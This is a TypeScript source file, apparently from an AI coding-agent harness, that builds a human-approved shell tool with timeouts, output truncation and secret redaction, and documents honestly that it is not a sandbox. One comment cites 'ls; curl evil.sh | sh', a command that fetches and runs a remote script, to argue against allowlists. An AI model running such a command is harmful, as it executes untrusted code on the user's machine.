import type { LocalToolSpec, Repo } from '@harness/core';
import { cleanEnv, run } from './git.js';
import { redact } from './vault.js';

/**
 * Running a command, in the one directory a thread is allowed to touch.
 *
 * This is the tool that turns a chat app into something that can build
 * software: without it a bot can write a file and hope, because nothing can run
 * the tests and read the failure.
 *
 * FOUR THINGS HOLD IT IN PLACE, AND THEY ARE THE PRODUCT
 *
 * 1. `cwd` is set by us, from the thread's worktree. It is not an argument, so
 *    there is no parameter for a model to get wrong or be talked into. A
 *    command can still `cd` elsewhere, and a determined one can reach the rest
 *    of the disk -- this is a working directory, not a sandbox, and the tool
 *    description says so rather than implying an isolation that is not there.
 *
 * 2. `readOnly: false`, always. There is no "safe command" list. `ls` is
 *    read-only right up until it is `ls; curl evil.sh | sh`, and a list of
 *    harmless-looking binaries is a list of things to hide behind.
 *
 * 3. `kind: 'shell'`. It reaches the shell card in the UI, and it reaches the
 *    rule in `applyApprovalPolicy` that refuses to run a command in an
 *    unattended run -- even for a bot the user set to `auto`.
 *
 * 4. `targetFor` returns the command. "Always allow for this session" is keyed
 *    on the target, so without this one click on `npm test` would authorise
 *    every command for the rest of the session. See `ruleFor`.
 *
 * WHAT THIS IS NOT
 *
 * It is not a sandbox. There is no container, no namespace, no seccomp, and no
 * network policy -- a command can reach the network exactly as the user can.
 * Claiming otherwise would be worse than not having it, because somebody would
 * rely on the claim. Isolation is a later milestone and an honest one; the
 * approval gate is what stands between a model and this machine today.
 */

/** Long enough for a test suite, short enough that a hang is not forever. */
const DEFAULT_TIMEOUT_MS = 120_000;
const MAX_TIMEOUT_MS = 600_000;

/** Output kept per stream. A failing test run has to survive this intact. */
const HEAD_CHARS = 20_000;
const TAIL_CHARS = 20_000;

export interface ShellToolContext {
  repo: Repo;
  /** Absolute path to this thread's worktree. Resolved before the tool is built. */
  cwd: string;
  branch: string;
}

const asString = (v: unknown, fallback = ''): string =>
  typeof v === 'string' ? v : fallback;

export function buildShellTool(ctx: ShellToolContext): LocalToolSpec {
  return {
    name: 'shell',
    kind: 'shell',
    readOnly: false,
    description:
      `Run a command in the ${ctx.repo.name} repository and read its output. ` +
      `You are on branch ${ctx.branch}, in a checkout of your own that nobody else is using. ` +
      'Use this to build, run the tests, inspect the tree, and use git — this is how you find ' +
      'out whether a change actually works, so prefer running something over assuming. ' +
      'The command runs with a shell, so pipes and && work. ' +
      'It starts in the repository root every time: this is a fresh process, not a session, so ' +
      'a `cd` in one call is forgotten by the next — write `cd sub && npm test` in a single ' +
      'command instead. ' +
      'Commit and push with git as you would by hand. ' +
      'Each call needs a person to approve it, and they see the exact command, so write it ' +
      'plainly and do not chain unrelated work into one line.',
    parameters: {
      type: 'object',
      properties: {
        command: {
          type: 'string',
          description:
            'The command, exactly as you would type it in the repository root. One job per ' +
            'call — a person is reading this before it runs.',
        },
        why: {
          type: 'string',
          description: 'One short line on what you expect this to tell you. Shown to the person.',
        },
        timeoutSeconds: {
          type: 'number',
          description: `Optional. Default ${DEFAULT_TIMEOUT_MS / 1000}, maximum ${
            MAX_TIMEOUT_MS / 1000
          }. Raise it for a slow test suite.`,
        },
      },
      required: ['command'],
    },

    // The card shows the command, and any "always allow" minted from it is
    // scoped to that exact command. Trimmed for the key's sake; the untrimmed
    // text is still what runs.
    targetFor: (args) => asString((args as { command?: unknown } | null)?.command).trim(),

    handler: async (args) => {
      const a = (args ?? {}) as { command?: unknown; timeoutSeconds?: unknown };
      const command = asString(a.command).trim();
      if (!command) return { ok: false, error: 'command was empty.' };

      const asked =
        typeof a.timeoutSeconds === 'number' && Number.isFinite(a.timeoutSeconds)
          ? Math.round(a.timeoutSeconds * 1000)
          : DEFAULT_TIMEOUT_MS;
      const timeoutMs = Math.min(Math.max(asked, 1_000), MAX_TIMEOUT_MS);

      /*
       * `shell: true`, deliberately, and this is the one place in the daemon
       * that does it.
       *
       * A command without a shell cannot pipe, cannot `&&`, and cannot glob,
       * which is most of what running a build looks like. The usual reason to
       * refuse is injection — but the string being interpolated is the string a
       * human just read on an approval card and approved, and there is no
       * second, more-trusted argument for it to escape into. The shell is the
       * feature; the card is the control.
       */
      const res = await run(shellFile(), [shellFlag(), command], {
        cwd: ctx.cwd,
        timeoutMs,
        env: cleanEnv(),
        shell: false,
      });

      const stdout = clamp(res.stdout);
      const stderr = clamp(res.stderr);

      return {
        // `ok` is the command's own verdict. A failing test suite is a
        // successful tool call that reports a failure, and the model has to be
        // able to tell those apart to do anything useful with the output.
        ok: res.ok,
        exitCode: res.code,
        timedOut: res.timedOut,
        command,
        cwd: ctx.cwd,
        branch: ctx.branch,
        // Redacted for the same reason every other model-visible string is: this
        // goes into the transcript, onto disk, and into the next prompt, and a
        // build log can print a token.
        stdout: redact(stdout.text),
        stderr: redact(stderr.text),
        truncated: stdout.truncated || stderr.truncated,
        ...(res.timedOut
          ? {
              note:
                `Killed after ${Math.round(timeoutMs / 1000)}s. If it needs longer, say so and ` +
                `pass timeoutSeconds — do not simply run it again.`,
            }
          : {}),
      };
    },
  };
}

/** `cmd.exe` on Windows, `sh` elsewhere. Neither is `bash -l`: a login shell runs the user's dotfiles. */
function shellFile(): string {
  return process.platform === 'win32' ? (process.env.COMSPEC ?? 'cmd.exe') : '/bin/sh';
}

function shellFlag(): string {
  return process.platform === 'win32' ? '/d/s/c' : '-c';
}

/**
 * Keep the head and the tail, drop the middle.
 *
 * A failing test run puts the summary at the end and the first error near the
 * start; a plain `slice(0, n)` throws away the half that says what went wrong.
 * The marker states how much is missing so the model does not read the two
 * halves as contiguous and reason about a line that was never adjacent.
 */
function clamp(text: string): { text: string; truncated: boolean } {
  if (text.length <= HEAD_CHARS + TAIL_CHARS) return { text, truncated: false };
  const dropped = text.length - HEAD_CHARS - TAIL_CHARS;
  return {
    truncated: true,
    text:
      `${text.slice(0, HEAD_CHARS)}\n\n… [${dropped.toLocaleString()} characters cut from the ` +
      `middle of this output] …\n\n${text.slice(-TAIL_CHARS)}`,
  };
}
